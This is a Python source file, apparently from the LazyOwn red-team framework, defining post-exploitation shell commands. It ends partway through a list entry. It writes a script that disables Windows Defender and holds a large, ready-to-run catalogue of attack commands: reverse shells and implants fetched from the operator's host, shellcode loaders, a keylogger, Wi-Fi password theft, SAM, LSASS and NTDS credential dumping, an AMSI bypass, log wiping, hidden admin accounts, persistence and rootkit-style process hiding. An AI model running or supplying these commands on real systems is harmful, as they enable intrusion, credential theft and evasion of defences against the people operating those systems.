"""Post-Exploitation command set.

Phase 04 — commands for post-exploitation tasks: webshells, AV
bypass, automated enumeration, shellcode generation, and payload
creation. Active and registered via :class:`LazyOwnCommandSet`.
"""

from __future__ import annotations

import argparse
import base64
import glob
import json
import os
import shlex
import shutil
import subprocess
import sys
import time
from datetime import datetime

import cmd2
import requests

import utils as _lazy_utils
from cli.commands._base import LazyOwnCommandSet
from modules.categories import post_exploitation_category
from modules.llm_yaml_repair import (
    create_synthetic_yaml,
    manual_yaml_extraction,
    parse_yaml_response,
    preprocess_llm_response,
    save_playbook,
)
from utils import (
    GREEN,
    RESET,
    YELLOW,
    AESencrypt,
    check_lhost,
    clean_html,
    copy2clip,
    dropFile,
    extract,
    generate_index,
    generate_xor_key,
    get_credentials,
    get_users_dic,
    is_binary_present,
    load_adversary,
    parse_nmap_csv,
    print_error,
    print_msg,
    print_warn,
    replace_placeholders,
    salida_strace,
    shellcode_to_sylk,
    teclado_usuario,
    timedelta,
    timezone,
    urandom,
)


class PostExploitationCommandSet(LazyOwnCommandSet):
    """Post-Exploitation phase commands."""

    phase = "postexp"
    category = "04. Post-Exploitation"

    @cmd2.with_category(post_exploitation_category)
    def do_lazywebshell(self, line):
        """Run LazyOwn webshell server on port 8888."""
        print_msg("Running Server in localhost:8888/cgi-bin/lazywebshell.py")
        proc = subprocess.Popen(
            ["python3", "-m", "http.server", "8888", "--cgi"],
            cwd="modules",
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            shell=False,
        )
        print_msg(f"Webshell server started pid={proc.pid} cwd=modules port=8888")

    @cmd2.with_category(post_exploitation_category)
    def do_disableav(self, line):
        """Create a VBS script to attempt disabling Windows Defender."""
        vbs_content = """
Set objShell = CreateObject("Wscript.Shell")
objShell.Run("powershell -Command Start-Process cmd -Verb RunAs"), 0, True
objShell.Run("powershell -Command Set-MpPreference -DisableRealtimeMonitoring $true"), 0, True
objShell.Run("powershell -Command Set-MpPreference -DisableIOAVProtection $true"), 0, True
objShell.Run("powershell -Command Add-MpPreference -ExclusionPath 'C:\\'"), 0, True
"""
        with open("sessions/aav.vbs", "w") as f:
            f.write(vbs_content)
        print_msg("[+] VBS script created at sessions/aav.vbs")

    @cmd2.with_category(post_exploitation_category)
    def do_mimikatzpy(self, line):
        """Run Mimikatz over Python (impacket style)."""
        self.cmd("python3 modules/mimikatz.py")

    @cmd2.with_category(post_exploitation_category)
    def do_scavenger(self, line):
        """Run the Scavenger post-exploitation data collector."""
        self.cmd("python3 modules/scavenger.py")

    @cmd2.with_category(post_exploitation_category)
    def do_follina(self, line):
        """Run the Follina (CVE-2022-30190) exploit setup."""
        self.cmd("python3 modules/follina.py")

    @cmd2.with_category(post_exploitation_category)
    def do_shellcode(self, line):
        """Generate and manage shellcode."""
        if not line:
            print_error("Usage: shellcode <options>")
            return
        self.cmd(f"python3 modules/shellcode.py {line}")

    @cmd2.with_category(post_exploitation_category)
    def do_ofuscatorps1(self, line):
        """Obfuscate a PowerShell script."""
        self.cmd(f"python3 modules/ofuscatorps1.py {line}")

    @cmd2.with_category(post_exploitation_category)
    def do_atomic_lazyown(self, line):
        """Execute atomic red-team tests via LazyOwn."""
        self.cmd(f"python3 modules/atomic_lazyown.py {line}")


for _lazy_name in dir(_lazy_utils):
    if not _lazy_name.startswith("_"):
        globals().setdefault(_lazy_name, getattr(_lazy_utils, _lazy_name))


del _lazy_utils, _lazy_name


class PostexpMigratedCommandSet(LazyOwnCommandSet):
    phase = "postexp"
    category = "04. Post-Exploitation"

    @cmd2.with_category("04. Post-Exploitation")
    def do_find(self, line=""):
        """
        Automates command execution based on a list of aliases and commands.

        1. Displays available aliases and their commands.
        2. Asks the user if they want to execute a specific command.
        3. If confirmed, displays the alias and command with a number.
        4. Executes the command and copies it to the clipboard.

        :param line: The command line input containing a keyword to filter the list of alias and command pairs.
        :type line: str
        :returns: None

        Manual execution:
        - Prepare the list of alias and command pairs in the format: "alias command".
        - Provide this list as input to the function.
        - Confirm the execution of the desired command when prompted.
        - Manually copy the command to the clipboard if needed.

        Note: Ensure `xclip` is installed and properly configured to use clipboard functionalities.
        """
        lhost = self.params["lhost"]
        lport = self.params["lport"]
        url = self.params["url"]
        domain = self.params["domain"]
        subdomain = self.params["subdomain"]
        domain = self.params["domain"]
        asub = domain.split(".") if domain else []
        name = asub[0] if len(asub) > 0 else ""
        ext = asub[1] if len(asub) > 1 else ""
        if not check_lhost(self.params["lhost"]):
            return
        commands_list = [
            ("LIN list file attributes on a Linux second extended file system", "lsattr -va"),
            ("LIN show opened ports", "netstat -an | grep -i listen"),
            (
                "LIN Find",
                "find / -type f \\( -iname '*cred*' -o -iname '*pass*' -o -iname 'credentials' -o -iname 'password' \\) -print -o -exec grep -i -l -e 'cred' -e 'pass' -e 'credentials' -e 'password' {} + 2>/dev/null",
            ),
            ("LIN find all suid files", "find / -type f -perm -04000 -ls"),
            ("LIN find suid files in current dir", "find . -type f -perm -04000 -ls"),
            ("LIN find all sgid files", "find / -type f -perm -02000 -ls"),
            ("LIN find sgid files in current dir", "find . -type f -perm -02000 -ls"),
            ("LIN find config.inc.php files", "find / -type f -name config.inc.php"),
            ("LIN find config* files", 'find / -type f -name "config*"'),
            ("LIN find config* files in current dir", 'find . -type f -name "config*"'),
            ("LIN find all writable folders and files", "find / -perm -2 -ls"),
            ("LIN find all writable folders and files in current dir", "find . -perm -2 -ls"),
            ("LIN find all service.pwd files", "find / -type f -name service.pwd"),
            ("LIN find service.pwd files in current dir", "find . -type f -name service.pwd"),
            ("LIN find all .htpasswd files", "find / -type f -name .htpasswd"),
            ("LIN find .htpasswd files in current dir", "find . -type f -name .htpasswd"),
            ("LIN find all .bash_history files", "find / -type f -name .bash_history"),
            ("LIN find .bash_history files in current dir", "find . -type f -name .bash_history"),
            ("LIN find all .fetchmailrc files", "find / -type f -name .fetchmailrc"),
            ("LIN find .fetchmailrc files in current dir", "find . -type f -name .fetchmailrc"),
            ("LIN find .kdb files", "find / -type f -name *.kdb 2>/dev/null"),
            ("LIN LazyOwn Implant", f"curl http://{self.params['lhost']}/r -o r && sh r &"),
            ("LIN ls", "ls -R | grep \":$\" | sed -e 's/:$//' -e 's/[^-][^\\/]*\\//--/g' -e 's/^/   /' -e 's/-/|/'"),
            (
                "LIN autorized keys",
                'cat /etc/passwd | grep -Ev "^#" | cut -d: -f6 | xargs -I {} sh -c \'file={}/.ssh/authorized_keys; if [ -f $file ]; then echo -n {} && echo ":" && cat $file | grep . && echo; fi\'',
            ),
            ("LIN Timers", "systemctl list-timers"),
            ("LIN python", "python3 -c 'import os; os.setuid(0); self.cmd(\"/bin/bash\")'"),
            (
                "LIN python shellcode.bin",
                f"python3 -c \"import base64, ctypes, urllib.request; url = 'http://{self.params['lhost']}/shellcode.bin'; response = urllib.request.urlopen(url); shellcode = base64.b64decode(response.read()); shellcode_buffer = ctypes.create_string_buffer(shellcode, len(shellcode)); shellcode_func = ctypes.cast(shellcode_buffer, ctypes.CFUNCTYPE(ctypes.c_void_p)); shellcode_func()\"",
            ),
            ("LIN pwnkit", f"curl -o PwnKit http://{self.params['lhost']}/PwnKit ; chmod +x ./PwnKit ; ./PwnKit"),
            ("LIN pwnkit", f"curl -o PwnKit http://{self.params['lhost']}/PwnKit32 ; chmod +x ./PwnKit ; ./PwnKit"),
            (
                "LIN Reverse Shell",
                f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>%261|nc {self.params['lhost']} {lport} >/tmp/f",
            ),
            ("LIN Get secret", f"nc -w 3 {self.params['lhost']} {lport} < secret.zip"),
            ("LIN Python3 stable Shell", "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'"),
            (
                "LIN SqlPAD Inyection",
                """{{ process.mainModule.require('child_process').exec('/bin/bash -c \\'bash -i >& /dev/tcp/{self.params['lhost']}/5555 0>&1\\'') }}""".replace(
                    "LIN {self.params['lhost']}", self.params["lhost"]
                ),
            ),
            ("LIN locate httpd.conf files", "locate httpd.conf"),
            ("LIN locate vhosts.conf files", "locate vhosts.conf"),
            ("LIN locate proftpd.conf files", "locate proftpd.conf"),
            ("LIN locate psybnc.conf files", "locate psybnc.conf"),
            ("LIN locate my.conf files", "locate my.conf"),
            ("LIN locate admin.php files", "locate admin.php"),
            ("LIN locate cfg.php files", "locate cfg.php"),
            ("LIN locate conf.php files", "locate conf.php"),
            ("LIN locate config.dat files", "locate config.dat"),
            ("LIN locate config.php files", "locate config.php"),
            ("LIN locate config.inc files", "locate config.inc"),
            ("LIN locate config.inc.php", "locate config.inc.php"),
            ("LIN locate config.default.php files", "locate config.default.php"),
            ("LIN locate config* files", "locate config"),
            ("LIN locate .conf files", "locate '.conf'"),
            ("LIN locate .pwd files", "locate '.pwd'"),
            ("LIN locate .sql files", "locate '.sql'"),
            ("LIN locate .htpasswd files", "locate '.htpasswd'"),
            ("LIN locate .bash_history files", "locate '.bash_history'"),
            ("LIN locate .mysql_history files", "locate '.mysql_history'"),
            ("LIN locate .fetchmailrc files", "locate '.fetchmailrc'"),
            ("LIN locate backup files", "locate backup"),
            (
                "LIN Hide connections",
                "echo 'netstat(){ command netstat \"$@\" | grep -Fv -e :31337 -e {self.params['lhost']}; }' >> ~/.bashrc \\ \n && touch -r /etc/passwd ~/.bashrc".replace(
                    "{self.params['lhost']}", self.params["lhost"]
                ),
            ),
            (
                "LIN Hide connections Offuscated",
                'X=\'netstat(){ command netstat "$@" | grep -Fv -e :31337 -e {self.params[\'lhost\']}; }\' \n echo "eval \\$(echo $(echo "$X" | xxd -ps -c1024)|xxd -r -ps) #Initialize PRNG" >>~/.bashrc \\ \n && touch -r /etc/passwd ~/.bashrc'.replace(
                    "{self.params['lhost']}", self.params["lhost"]
                ),
            ),
            (
                "LIN Hide connections binary Offuscated",
                'echo -e "#! /bin/bash \n exec /usr/bin/netstat "\\$@" | grep -Fv -e :22 -e {self.params[\'lhost\']}" >/usr/local/sbin/netstat \\ \n && chmod 755 /usr/local/sbin/netstat \\ \n && touch -r /usr/bin/netstat /usr/local/sbin/netstat'.replace(
                    "{self.params['lhost']}", self.params["lhost"]
                ),
            ),
            (
                "Lin Hide process monrev as user",
                "echo 'ps(){ command ps \"$@\" | exec -a GREP grep -Fv -e monrev  -e GREP; }' >>~/.bashrc \\ \n && touch -r /etc/passwd ~/.bashrc",
            ),
            (
                "Lin Hide pid as Root",
                'hide() { \n     [[ -L /etc/mtab ]] && { cp /etc/mtab /etc/mtab.bak; mv /etc/mtab.bak /etc/mtab; } \n     _pid=${1:-$$} \n     [[ $_pid =~ ^[0-9]+$ ]] && { mount -n --bind /dev/shm /proc/$_pid && echo "[THC] PID $_pid is now hidden"; return; } \n     local _argstr \n     for _x in "${@:2}"; do _argstr+=" \'${_x//\'/\'"\'"\'}\'"; done \n     [[ $(bash -c "ps -o stat= -p \\$\\$") =~ \\+ ]] || exec bash -c "mount -n --bind /dev/shm /proc/\\$\\$; exec "$1" $_argstr" \n    bash -c "mount -n --bind /dev/shm /proc/\\$\\$; exec "$1" $_argstr" \n }',
            ),
            (
                "LIN locate priv iot files",
                'powershell -c "$credential = import-clixml -path C:\\Data\\Users\\app\\iot-admin.xml;$credential.GetNetworkCredential().password"',
            ),
            ("LIN lsof LISTEN PORTS", "sudo lsof -i -P -n | grep LISTEN"),
            ("LIN Screenshot", "xwd -root -out screenshot.xwd && convert screenshot.xwd screenshot.png"),
            (
                "SQL MSSQL exfiltrate files",
                "SELECT * FROM OPENROWSET(BULK N'C:\\users\\administrator\\desktop\\root.txt', SINGLE_CLOB) AS Contents",
            ),
            ("WIN Enum App Lock Policy", "get-applockerpolicy -effective | select -expandproperty rulecollections"),
            (
                "WIN Enum Installer Policy",
                "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated",
            ),
            (
                "WIN Rrev Shell",
                f'$sm=(New-Object Net.Sockets.TCPClient("{self.params["lhost"]}",{lport})).GetStream();[byte[]]$bt=0..65535|%{{0}};while(($i=$sm.Read($bt,0,$bt.Length)) -ne 0){{;$d=(New-Object Text.ASCIIEncoding).GetString($bt,0,$i);$st=([text.encoding]::ASCII).GetBytes((iex $d 2>&1));$sm.Write($st,0,$st.Length)}}',
            ),
            (
                "WIN WifiGrab",
                "powershell -NoP -NonI -W Hidden -Exec Bypass \"(netsh wlan show profiles) | Select-String '\\:(.+)$' | %{$name=$_.Matches.Groups[1].Value.Trim(); $_} | %{(netsh wlan show profile name=$name key=clear)} | Select-String 'Key Content\\W+\\:(.+)$' | %{$pass=$_.Matches.Groups[1].Value.Trim(); $_} | %{[PSCustomObject]@{ PROFILE_NAME=$name;PASSWORD=$pass }} | Export-Csv c:\\windows\\temp\\temp.csv; cp c:\\windows\\temp\\temp.csv -destination $((gwmi -Query \\\"Select * from Win32_LogicalDisk where VolumeName='USB_DRIVE_LABEL'\\\").DeviceID); ri c:\\windows\\temp\\temp.csv -force",
            ),
            (
                "WIN Keylogger",
                '$code = {function My-Keypresses($Path="$env:temp\\mykeypress.txt") \n{\n  $signatures = @\'\n[DllImport("user32.dll", CharSet=CharSet.Auto, ExactSpelling=true)] \npublic static extern short GetAsyncKeyState(int virtualKeyCode); \n[DllImport("user32.dll", CharSet=CharSet.Auto)]\npublic static extern int GetKeyboardState(byte[] keystate);\n[DllImport("user32.dll", CharSet=CharSet.Auto)]\npublic static extern int MapVirtualKey(uint uCode, int uMapType);\n[DllImport("user32.dll", CharSet=CharSet.Auto)]\npublic static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpkeystate, System.Text.StringBuilder pwszBuff, int cchBuff, uint wFlags);\n\'@\n\n  $API = Add-Type -MemberDefinition $signatures -Name \'Win32\' -Namespace API -PassThru\n    \n  $null = New-Item -Path $Path -ItemType File -Force\n\n  try\n  {\n\n    while ($true) {\n      Start-Sleep -Milliseconds 40\n      \n      for ($ascii = 9; $ascii -le 254; $ascii++) {\n        $state = $API::GetAsyncKeyState($ascii)\n\n        if ($state -eq -32767) {\n          $null = [console]::CapsLock\n\n          $virtualKey = $API::MapVirtualKey($ascii, 3)\n\n          $kbstate = New-Object Byte[] 256\n          $checkkbstate = $API::GetKeyboardState($kbstate)\n\n          $mychar = New-Object -TypeName System.Text.StringBuilder\n\n          $success = $API::ToUnicode($ascii, $virtualKey, $kbstate, $mychar, $mychar.Capacity, 0)\n\n          if ($success) \n          {\n            [System.IO.File]::AppendAllText($Path, $mychar, [System.Text.Encoding]::Unicode) \n          }\n        }\n      }\n    }\n  }\n  finally\n  {\n  }\n}}; $timeoutSeconds = 10; $j = Start-Job -ScriptBlock $code; if (Wait-Job $j -Timeout $timeoutSeconds) { Receive-Job $j }; Remove-Job -force $j',
            ),
            (
                "WIN CREATE USER",
                'powershell $pass = ConvertTo-SecureString "Lazy0wn#1" -AsPlainText -Force; New-LocalUser "lazyown" -Password $pass; Add-LocalGroupMember -Group "Administrators" -Member "lazyown" ',
            ),
            (
                "WIN CREATE USER 2",
                'net user lazyown abc123! /add /self.params[\'domain\'] ; net group "Exchange Windows Permissions" lazyown /add ; net localgroup "Remote Management Users" lazyown /add',
            ),
            (
                "WIN Add-ObjectACL",
                f"$pass = convertto-securestring 'abc123!' -asplain -force ; $cred = new-object system.management.automation.pscredential('htb\\lazyown', $pass) ; Add-DomainObjectAcl -Credential $cred -TargetIdentity \"DC={name}, DC={ext}\" -PrincipalIdentity lazyown -Rights DCSync",
            ),
            ("WIN find password", 'findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.git *.ps1 *.yml'),
            ("WIN equivalent to whoami", "echo %USERPROFILE%"),
            ("WIN Find index.php in current dir", "dir /s /w /b index.php"),
            ("WIN Find *config*.php in current dir", "dir /s /w /b *config*.php"),
            ("WIN Show active connections", "netstat -an"),
            ("WIN Show running services", "net start"),
            ("WIN User accounts", "net user"),
            ("WIN Show computers", "net view"),
            ("WIN Hiding the file beacon.exe", "attrib.exe +h .\\beacon.exe"),
            (
                "WIN set self.params['lhost'] as TrustedHost",
                f'Set-Item WSMan:\\localhost\\Client\\TrustedHosts -Value "{self.params["lhost"]}" -Force',
            ),
            (
                "WIN Hellbird",
                f"powershell -ep bypass -c \"IWR http://{self.params['lhost']}/hellbird.ps1 -OutFile hellbird.ps1; .\\hellbird.ps1 -Target windows -Url 'http://{self.params['lhost']}/shellcode_windows.txt' -Key '0x33'\"",
            ),
            ("WIN self.params['domain'] trust", "nltest /domain_trusts"),
            (
                "WIN check relationship",
                "([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()",
            ),
            ("WIN Trust all AD", "Get-ADTrust -Filter *"),
            (
                "WIN WinPwn",
                f"iex(new-object net.webclient).downloadstring('https://{self.params['lhost']}/WinPwn.ps1')",
            ),
            (
                "WIN Show computers",
                f'net use \\\\{self.params["rhost"]} "{self.params["start_pass"]}" /u:{self.params["domain"]}\\{self.params["start_user"]}',
            ),
            ("WIN Save SAM 2", "C:\\Windows\\System32\\reg.exe save hklm\\sam sam.hive"),
            ("WIN Delete Logs", "wevtutil cl system ; wevtutil cl security ; wevtutil cl application"),
            (
                "WIN Save SAM",
                f'wmic /node:{self.params["rhost"]} /user:{self.params["start_user"]} /password:{self.params["start_pass"]} process call create "cmd.exe /c reg save HKLM\\sam C:\\Windows\\Temp\\sam.save"',
            ),
            (
                "WIN Save SECURITY",
                f'wmic /node:{self.params["rhost"]} /user:{self.params["start_user"]} /password:{self.params["start_pass"]} process call create "cmd.exe /c reg save HKLM\\security C:\\Windows\\Temp\\security.save"',
            ),
            (
                "WIN Save SYSTEM",
                f'wmic /node:{self.params["rhost"]} /user:{self.params["start_user"]} /password:{self.params["start_pass"]} process call create "cmd.exe /c reg save HKLM\\system C:\\Windows\\Temp\\system.save"',
            ),
            ("WIN Show System Network", f"route print ; tracert -h 2 {self.params['rhost']} ; ipconfig /displaydns"),
            ("WIN Show creds", "procdump.exe -accepteula -ma lsass.exe С:\\Windows\\Temp\\mem.dmp"),
            ("WIN enum sysinfo", "hostname ; systeminfo ; cmd /c echo list volume |diskpart"),
            ("WIN ping to user", f'cmd.exe /c C: & cd\\ & cd "" & ping {self.params["lhost"]} -n 1'),
            ("WIN connected network drives:", 'cmd.exe /c C: & cd\\ & cd "" & net use'),
            (
                "WIN connect remote hosts via SMB",
                f'cmd.exe /c C: & cd\\ & cd "" & net use \\\\{self.params["rhost"]} /u:{self.params["domain"]}\\{self.params["start_user"]} {self.params["start_pass"]}',
            ),
            (
                "WIN wmic lateral mov",
                f'cmd.exe /c C: & cd\\ & cd "" & wmic /node:{self.params["rhost"]} /user:{self.params["domain"]}\\{self.params["start_user"]} /password:{self.params["start_pass"]} process call create "whoami"',
            ),
            (
                "WIN user.txt FLAG",
                "Get-ChildItem -Path C:\\ -Include user.txt -File -Recurse -ErrorAction SilentlyContinue -Force",
            ),
            ("WIN tscon active session id 2", "tscon 2 /dest:console"),
            ("WIN shado hijack session id 2 rdp", "mstsc /shadow:2 /noconsentprompt /control /v:dc1_host"),
            (
                "WIN Mimikatz ps1",
                f"IEX (New-Object Net.WebClient).DownloadString('http://{self.params['lhost']}/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds",
            ),
            (
                "WIN sc.exe change admin pass",
                f'sc.exe config browser binpath="C:\\windows\\system32\\cmd.exe /c net user administrator {self.params.get("backdoor_password", "CHANGE_ME")}"',
            ),
            ("WIN firewall off", "netsh advfirewall set allprofiles state off"),
            ("WIN net use share", f"net.exe use T: \\\\{self.params['lhost']}\\share /user:test test"),
            (
                "WIN AD Enum",
                "('AD_Computers: {0}' -f ([adsiSearcher]'(ObjectClass=computer)').FindAll().count); ([adsisearcher]'(&(objectCategory=user)(servicePrincipalName=*))').FindAll()",
            ),
            (
                "WIN Post Exploit Amnesiac",
                f"iex(new-object net.webclient).downloadstring('http://{self.params['lhost']}/Amnesiac.ps1');Amnesiac",
            ),
            (
                "WIN Post Exploit AmnesiacShell",
                f"iex(new-object net.webclient).downloadstring('http://{self.params['lhost']}/Amnesiac_ShellReady.ps1');Amnesiac",
            ),
            (
                "WIN Post Exploit SMBRemoting",
                f"iex(new-object net.webclient).downloadstring('http://{self.params['lhost']}/Invoke-SMBRemoting.ps1');Invoke-SMBRemoting -ComputerName \"{subdomain}.{self.params['domain']}\"",
            ),
            (
                "WIN Install ssh",
                'Start-Process "msiexec.exe" -ArgumentList "/i `"C:\\users\\grisun0\\documents\\OpenSSH-Win64-v9.8.1.0.msi`" /quiet" -Wait',
            ),
            ("WIN ssh start service", "Start-Service sshd"),
            ("WIN ssh start service at boot", "Set-Service -Name sshd -StartupType 'Automatic'"),
            (
                "WIN SSH ALLOW FIREWALL",
                "New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22",
            ),
            ("WIN SSH get state", "Get-Service -Name sshd"),
            ("WIN run dll netsh", "netsh add helper C:\\users\\grisun0\\documents\\netshhelper.dll ; netsh"),
            ("WIN ARP Table", "arp -a"),
            ("WIN Screenshot", "Add-Type -AssemblyName System.Windows.Forms"),
            ("WIN Disable Firewall", "netsh advfirewall set allprofiles state off"),
            ("WIN new user", "net user lazyown Lazy#Password123 /add"),
            ("WIN system info", "systeminfo > info.txt"),
            ("WIN netstat ano", "netstat -ano > network.txt"),
            ("WIN Steal Wifi", "netsh wlan show profile name=* key=clear > wifi.txt"),
            (
                "WIN are we from Admin gropup ?",
                "(New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)",
            ),
            ("WIN Get-LocalUser Sid", "Get-LocalUser -Name $env:USERNAME | Select sid"),
            ("WIN PowerView.ps1", "powershell-import PowerView.ps1 ; powershell Get-self.params['domain']"),
            (
                "WIN Sharp Persist",
                f'SharPersist.exe -t reg -c "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -a "-nop -w hidden IEX ((new-object net.webclient).downloadstring(\'http://{self.params["lhost"]}/ps.ps1\'))" -k "hkcurun" -v "b0x" -m add',
            ),
            (
                "WIN Persist manual",
                f"REG ADD HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run  /t REG_SZ  /v box2 /d \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden IEX ((new-object net.webclient).downloadstring('http://{self.params['lhost']}/ps.ps1'))\"",
            ),
            ("WIN Cheks if a VM", 'reg query HKLM\\SYSTEM /s | findstr /S "VirtualBox VBOX VMWare"'),
            (
                "WIN Unquoted service paths",
                'Get-CIMInstance -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\\Windows*" -and $_.PathName -notlike \'"*\'} | select PathName,DisplayName,Name',
            ),
            ("WIN DNS records enum", f"Get-DnsRecord -RecordType A -ZoneName FQDN -Server {self.params['domain']}"),
            (
                "WIN Find bookmarks",
                'type "C:\\Users\\%USERNAME%\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Bookmarks.bak" | findstr /c "name url" | findstr /v "type"',
            ),
            (
                "WIN Proxy Aware PS",
                '$w=(New-Object Net.WebClient);$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;IEX $w.DownloadString("<url>")',
            ),
            (
                "WIN wmic exec",
                f'wmic.exe /node:{self.params["lhost"]} /user:username /password:pass process call create cmd.exe /c " command "',
            ),
            ("WIN AV Cripple", '"%Program Files%\\Windows Defender\\MpCmdRun.exe" -RemoveDefinitions -All'),
            (
                "WIN multiple RDP",
                "reg add HKLM\\System\\CurrentControlSet\\Control\\TerminalServer /v fSingleSessionPerUser /d 0 /f",
            ),
            (
                "WIN Reg Query Uninstall",
                "cmd /c REG QUERY HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
            ),
            ("WIN Reg Query WinLogon", 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"'),
            (
                "WIN Reg hidde grisun0 local admin",
                'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList" /t REG_DWORD /v grisun0 /d 0 /f',
            ),
            (
                "WIN Enum AV folder protected",
                '& "C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -Scan -ScanType 3 -File "C:\\folder_to_check\\|*"',
            ),
            ("WIN Force Install", "Set __COMPAT_LAYER=RunAsInvoker ; Start Shell64.exe"),
            ("WIN IP Configuration", "ipconfig /all"),
            (
                "WIN Disable AMSI",
                "$AmsiUtils = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils') \\n $AmsiInitFailed = $AmsiUtils.GetField('amsiInitFailed', 'NonPublic,Static') \\n $AmsiInitFailed.SetValue($null,$true)",
            ),
            (
                "WIN Create Snapshot:C",
                "vssadmin CREATE SHADOW /For=C: \r\n cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit c:\\NTDS.dit",
            ),
            ("WIN copy sam1", "reg.exe save hklm\\sam C:\\sam.save"),
            ("WIN copy sam2", "reg.exe save hklm\\system C:\\system.save"),
            ("WIN copy sam3", "reg.exe save hklm\\security C:\\security.save"),
            (
                "WIN get lsass",
                "Get-Process lsass (obtener el PID del proceso lsass) \r\n rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 672 C:\\lsass.dmp full",
            ),
            (
                "WIN Execute shellcode",
                f"powershell -Command \"$url='http://{self.params['lhost']}/shellcode.bin'; $shellcodeBase64=(Invoke-RestMethod -Uri $url -Method Get); $shellcode=[System.Convert]::FromBase64String($shellcodeBase64); $shellcodeBuffer=[System.Runtime.InteropServices.Marshal]::AllocHGlobal($shellcode.Length); [System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $shellcodeBuffer, $shellcode.Length); $functionDelegate=[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($shellcodeBuffer, [System.Action]); $functionDelegate.Invoke(); [System.Runtime.InteropServices.Marshal]::FreeHGlobal($shellcodeBuffer)\"",
            ),
            (
                "WIN L00T",
                "$env:APPDATA;$files=ChildItem -Path $env:USERPROFILE\\ -Include *.doc,*.xps,*.xls,*.ppt,*.pps,*.wps,*.wpd,*.ods,*.odt,*.lwp,*.jtd,*.pdf,*.zip,*.rar,*.docx,*.url,*.xlsx,*.pptx,*.ppsx,*.pst,*.ost,*psw*,*pass*,*login*,*admin*,*sifr*,*sifer*,*vpn,*.jpg,*.txt,*.lnk -Recurse -ErrorAction SilentlyContinue | Select -ExpandProperty FullName; Compress-Archive -LiteralPath $files -CompressionLevel Optimal -DestinationPath $env:APPDATA\\Draft.Zip -Force",
            ),
            ("WIN disable exec policy", "Set-ExecutionPolicy Bypass -Scope LocalMachine -Force"),
            ("WIN RemoteSigned", "Set-ExecutionPolicy RemoteSigned -Scope Process"),
            ("WIN Disable defender", "Set-MpPreference -SubmitSamplesConsent 2 -MAPSReporting 0"),
            (
                "WIN DIsable Windows Defender AV",
                "Dism /online /Disable-Feature /FeatureName:Windows-Defender /Remove /NoRestart /quiet",
            ),
            ("WIN Disable Realtime Defender", "Set-MpPreference -DisableRealtimeMonitoring $true"),
            (
                "WIN sam",
                "cd / ; mkdir Temp ; reg save hklm\\sam c:\\Temp\\sam ; reg save hklm\\system c:\\Temp\\system ; cd Temp ; download sam ; download system",
            ),
            ("WIN PYPYKATZ", "pypykatz registry --sam sam system"),
            ("WIN WEB Inyection", "abc.txt | powershell -enc "),
            (
                "WIN WEB Inyection",
                "abc.txt | net user lazyown abc123! /add ; net localgroup administrators lazyown /add",
            ),
            (
                "WIN ReverShell winbase64encode",
                f"echo -n \"IEX(New-Object System.Net.WebClient).DownloadString('http://{self.params['lhost']}/Invoke-PowerShellTcp.ps1')\" | iconv -t UTF-16LE | base64 -w0",
            ),
            (
                "WIN ReverShell echo",
                f"echo 'Invoke-PowerShellTcp -Reverse -IPAddress {self.params['lhost']} -Port {lport}' >> sessions/Invoke-PowerShellTcp.ps1",
            ),
            ("WIN enum locker", "get-applockerPolicy -effective -xml"),
            ("WIN enum Policy", "get-applockerpolicy -effective | select -expandproperty rulecollections"),
            (
                "WIN enum WMI access",
                'netsh advfirewall firewall set rule group="windows management instrumentation (wmi)" new enable=yes',
            ),
            (
                "WIN Identify Exclusions",
                '& "C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -Scan -ScanType 3 -File "C:\\folder_to_check\\|*"',
            ),
            ("WIN ADSync", "Get-Item -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\ADSync"),
            (
                "WIN ADSync Property",
                'Get-ItemProperty -Path "C:\\Program Files\\Microsoft Azure AD Sync\\Bin\\miiserver.exe" | Format-list -Property * -Force',
            ),
            (
                "WIN ADSync Sql",
                f'sqlcmd -S {subdomain} -Q "use ADsync; select instance_id,keyset_id,entropy from mms_server_configuration"',
            ),
            (
                "WIN LazyOwn Implant",
                f'Start-Process powershell -ArgumentList "-NoProfile -WindowStyle Hidden -Command `"iwr -uri  http://{self.params["lhost"]}/w -OutFile z.ps1 ; .\\z.ps1`""',
            ),
            ("WEB Beef Payload", f'<script src="http://{self.params["lhost"]}:3000/hook.js"></script>'),
            (
                "WEB linkedin.com workers scrapper",
                'var employees = []; employees = employees.concat(document.getElementsByTagName("h3")); for(var i=0;i<employees[0].length;i++){ 	console.log(employees[0][i].innerHTML) }',
            ),
            (
                'WEB Google site:linkedin.com/in "Company Name"',
